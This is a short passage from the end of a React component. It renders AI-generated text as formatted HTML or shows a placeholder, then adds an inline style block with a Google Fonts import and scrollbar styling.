                  ? <div dangerouslySetInnerHTML={{ __html: fmtAI(aiText) }} />
                  : <div style={{ color:"#94a3b8", fontSize:".8rem" }}>{t.aiReady}</div>}
            </div>
          </div>
        )}
      </div>

      <style>{`
        @import url('https://fonts.googleapis.com/css2?family=Tajawal:wght@400;700;900&display=swap');
        * { box-sizing: border-box; }
        ::-webkit-scrollbar { width: 4px; }
        ::-webkit-scrollbar-thumb { background: #cbd5e1; border-radius: 4px; }
      `}</style>
    </div>
  );
}
